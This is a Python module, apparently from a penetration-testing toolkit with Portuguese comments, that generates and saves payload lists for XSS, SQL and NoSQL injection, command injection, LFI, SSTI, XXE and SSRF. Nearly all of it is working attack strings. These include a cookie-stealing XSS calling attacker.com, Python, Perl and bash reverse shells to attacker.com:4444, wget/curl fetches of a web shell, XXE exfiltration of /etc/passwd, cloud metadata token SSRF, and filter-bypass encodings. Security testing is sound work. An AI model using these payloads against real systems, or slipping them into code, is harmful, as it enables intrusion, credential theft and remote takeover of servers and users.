"""Gerador de payloads para várias classes de vulnerabilidades.

Os geradores devolvem ``dict[str, list[str]]`` (categoria -> payloads). O dict
``PAYLOAD_GENERATORS`` mapeia nome -> função geradora e é consumido por ``run()``,
pela web e pelo MCP. Os arquivos são salvos em ``results/payloads/<tipo>/``.
"""
from __future__ import annotations

from datetime import datetime
from pathlib import Path
from typing import Callable

from core import console
from core.paths import results_root


def generate_xss_payloads() -> dict[str, list[str]]:
    """Gera payloads para XSS."""
    basic = [
        '<script>alert("XSS")</script>',
        '<img src=x onerror=alert("XSS")>',
        '<svg onload=alert("XSS")>',
        '"onmouseover="alert(\'XSS\')"',
        '<script>fetch("http://attacker.com?cookie="+document.cookie)</script>',
    ]

    advanced = [
        '<img src=x oneonerrorrror=alert("XSS")>',
        '<svg><script>alert("XSS")</script></svg>',
        '<body onload=alert("XSS")>',
        '<input autofocus onfocus=alert("XSS")>',
        '<video><source onerror=alert("XSS")>',
    ]

    bypass = [
        '<scr<script>ipt>alert("XSS")</scr</script>ipt>',
        '<script>eval(String.fromCharCode(97,108,101,114,116,40,34,88,83,83,34,41))</script>',
        '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">',
        '<svg><animate onbegin=alert("XSS") attributeName=x dur=1s>',
        '"><img src=x onerror=alert("XSS")><"',
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_sqli_payloads() -> dict[str, list[str]]:
    """Gera payloads para SQL Injection."""
    basic = [
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "admin'--",
        "' OR '1'='1'#",
    ]

    advanced = [
        "' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(user,':',password) FROM users--",
        "' AND 1=0 UNION ALL SELECT NULL,NULL,table_name FROM information_schema.tables--",
        "' AND 1=0 UNION ALL SELECT NULL,NULL,column_name FROM information_schema.columns WHERE table_name='users'--",
        "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(user,':',password,FLOOR(RAND(0)*2))x FROM users GROUP BY x)a)--",
        "' AND ExtractValue(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))--",
    ]

    bypass = [
        "' UnIoN SeLeCt 1,2,3--",
        "/**/UnIoN/**/SeLeCt/**/1,2,3--",
        "' /*!50000UnIoN*/ /*!50000SeLeCt*/ 1,2,3--",
        "' +UnIoN+SeLeCt+1,2,3--",
        "' %55nIoN %53eLeCt 1,2,3--",
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_rce_payloads() -> dict[str, list[str]]:
    """Gera payloads para Remote Code Execution."""
    basic = [
        ";ls",
        "& whoami",
        "| cat /etc/passwd",
        "; id",
        "& ping -c 1 attacker.com",
    ]

    advanced = [
        "`wget http://attacker.com/shell.php`",
        "$(curl http://attacker.com/shell.php)",
        ";python -c 'import socket,subprocess;s=socket.socket();s.connect((\"attacker.com\",4444));subprocess.call([\"/bin/sh\",\"-i\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'",
        "|bash -i >& /dev/tcp/attacker.com/4444 0>&1",
        ";perl -e 'use Socket;$i=\"attacker.com\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
    ]

    bypass = [
        "w'h'o'am'i",
        "w\"h\"o\"am\"i",
        "w\\ho\\am\\i",
        "%0als",
        "cat${IFS}/etc/passwd",
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_lfi_payloads() -> dict[str, list[str]]:
    """Gera payloads para Local File Inclusion."""
    basic = [
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "php://filter/convert.base64-encode/resource=index.php",
    ]

    advanced = [
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//....//....//etc/passwd",
        "../../../etc/passwd%00",
        "php://filter/convert.base64-encode/resource=../../../etc/passwd",
        "expect://ls",
    ]

    bypass = [
        "..././..././..././etc/passwd",
        ".%2e/.%2e/.%2e/.%2e/etc/passwd",
        "%252e%252e%252fetc%252fpasswd",
        "/var/www/../../etc/passwd",
        "php:expect://ls",
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_ssti_payloads() -> dict[str, list[str]]:
    """Gera payloads para Server-Side Template Injection."""
    basic = [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "#{7*7}",
        "{7*7}",
    ]

    advanced = [
        "{{config.__class__.__init__.__globals__['os'].popen('ls').read()}}",
        "${T(java.lang.Runtime).getRuntime().exec('ls')}",
        "<%= system('ls') %>",
        "#{system('ls')}",
        "{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('ls')|attr('read')()}}",
    ]

    bypass = [
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "${T(java.lang.System).getenv()}",
        "<%= File.open('/etc/passwd').read %>",
        "#{session.inspect}",
        "{{config.__class__.__init__.__globals__}}",
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_xxe_payloads() -> dict[str, list[str]]:
    """Gera payloads para XML External Entity."""
    basic = [
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///etc/hostname">]><data>&file;</data>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "file:///proc/version">]><data>&file;</data>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><test>&xxe;</test>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///c:/windows/win.ini">]><root>&test;</root>',
    ]

    advanced = [
        '<!DOCTYPE test [<!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://attacker.com/?x=%file;\'>"> %eval; %exfil;]>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://attacker.com/?x=%file;\'>">%eval;%exfil;]>',
        '<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">%remote;]>',
        '<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "expect://ls">]><data>&file;</data>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "gopher://attacker.com:1234/_PAYLOAD">]><test>&xxe;</test>',
    ]

    bypass = [
        '<!DOCTYPE test [ <!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % all "<!ENTITY send SYSTEM \'http://attacker.com/?%file;\'>">%all;]>',
        '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk">%init;]><test><foo>%26send;</foo></test>',
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE test [<!ENTITY % payload SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">%payload;]>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "jar:file:///etc/passwd!/">]><root>&test;</root>',
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_ssrf_payloads() -> dict[str, list[str]]:
    """Gera payloads para Server-Side Request Forgery."""
    basic = [
        "http://127.0.0.1/admin",
        "http://localhost/admin",
        "http://[::1]/admin",
        "http://0.0.0.0/admin",
        "http://127.1/admin",
    ]

    advanced = [
        "http://169.254.169.254/latest/meta-data/",
        "http://instance-data/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://169.254.169.254/latest/user-data/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    ]

    bypass = [
        "http://127.1.1.1:80\\@127.2.2.2:80/",
        "http://127.1.1.1:80\\@@127.2.2.2:80/",
        "http://127.1.1.1:80:\\@@127.2.2.2:80/",
        "http://127.1.1.1:80#\\@127.2.2.2:80/",
        "http://0177.0.0.1/",
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


def generate_nosql_payloads() -> dict[str, list[str]]:
    """Gera payloads para NoSQL Injection."""
    basic = [
        '{"username": {"$ne": null}, "password": {"$ne": null}}',
        '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
        '{"username": {"$regex": "admin"}, "password": {"$ne": null}}',
        '{"username": "admin", "password": {"$regex": ".*"}}',
        '{"$where": "function() { return true; }"}',
    ]

    advanced = [
        '{"$or": [{"username": "admin"}, {"username": {"$regex": "adm", "$options": "i"}}]}',
        '{"username": {"$in": ["admin", "administrator", "root"]}}',
        '{"username": {"$regex": "^admin"}, "password": {"$exists": true}}',
        '{"$where": "this.password.match(/.*/)"}',
        '{"username": {"$elemMatch": {"$eq": "admin"}}}',
    ]

    bypass = [
        "true, $where: '1 == 1'",
        '{"username": {"$regex": "(?i)admin"}}',
        "username[$ne]=admin&password[$ne]=",
        '{"username": {"$not": {"$eq": "invalid"}}}',
        '{"$where": "return true"}',
    ]

    return {"basic": basic, "advanced": advanced, "bypass": bypass}


# Mapa nome -> função geradora. Consumido por run(), pela web e pelo MCP.
PAYLOAD_GENERATORS: dict[str, Callable[[], dict[str, list[str]]]] = {
    "xss": generate_xss_payloads,
    "sqli": generate_sqli_payloads,
    "rce": generate_rce_payloads,
    "lfi": generate_lfi_payloads,
    "ssti": generate_ssti_payloads,
    "xxe": generate_xxe_payloads,
    "ssrf": generate_ssrf_payloads,
    "nosql": generate_nosql_payloads,
}

# Rótulos amigáveis para o menu interativo.
_PAYLOAD_LABELS: dict[str, str] = {
    "xss": "Cross-Site Scripting (XSS)",
    "sqli": "SQL Injection (SQLi)",
    "rce": "Remote Code Execution (RCE)",
    "lfi": "Local File Inclusion (LFI)",
    "ssti": "Server-Side Template Injection (SSTI)",
    "xxe": "XML External Entity (XXE)",
    "ssrf": "Server-Side Request Forgery (SSRF)",
    "nosql": "NoSQL Injection",
}


def save_payloads(payload_type: str, payloads: dict[str, list[str]]) -> Path:
    """Salva os payloads em ``results/payloads/<tipo>/`` e retorna a pasta."""
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    base_dir = results_root() / "payloads" / payload_type
    base_dir.mkdir(parents=True, exist_ok=True)

    for category, payload_list in payloads.items():
        filepath = base_dir / f"{category}_payloads.txt"
        with filepath.open("w", encoding="utf-8") as f:
            f.write(f"# {payload_type.upper()} - {category.title()} Payloads\n")
            f.write(f"# Gerado em: {timestamp}\n\n")
            for payload in payload_list:
                f.write(f"{payload}\n")
        console.success(f"Payloads '{category}' salvos em: {filepath}")

    return base_dir


def run() -> None:
    """Entrada interativa do gerador de payloads."""
    console.section("Gerador de Payloads")
    console.info("Gera payloads para diversas classes de vulnerabilidades.")
    console.hint("Os arquivos são salvos em results/payloads/ para uso posterior.")

    keys = list(PAYLOAD_GENERATORS.keys())
    items = [(str(i), _PAYLOAD_LABELS.get(k, k.upper())) for i, k in enumerate(keys, 1)]

    while True:
        choice = console.menu(
            "Tipos de Payloads Disponíveis",
            items,
            back="0",
            back_label="Voltar ao menu principal",
        )
        if choice == "0":
            break

        key = keys[int(choice) - 1]
        generator = PAYLOAD_GENERATORS[key]
        label = _PAYLOAD_LABELS.get(key, key.upper())
        console.step(f"Gerando payloads para {label}...")

        try:
            payloads = generator()
            base_dir = save_payloads(key, payloads)
            total = sum(len(v) for v in payloads.values())
            console.success(f"{total} payloads gerados em: {base_dir}")
        except Exception as exc:  # noqa: BLE001
            console.error(f"Falha ao gerar payloads: {exc}")

        if not console.confirm("Deseja gerar outro tipo?", default=False):
            break

    console.info("Retornando ao menu principal...")
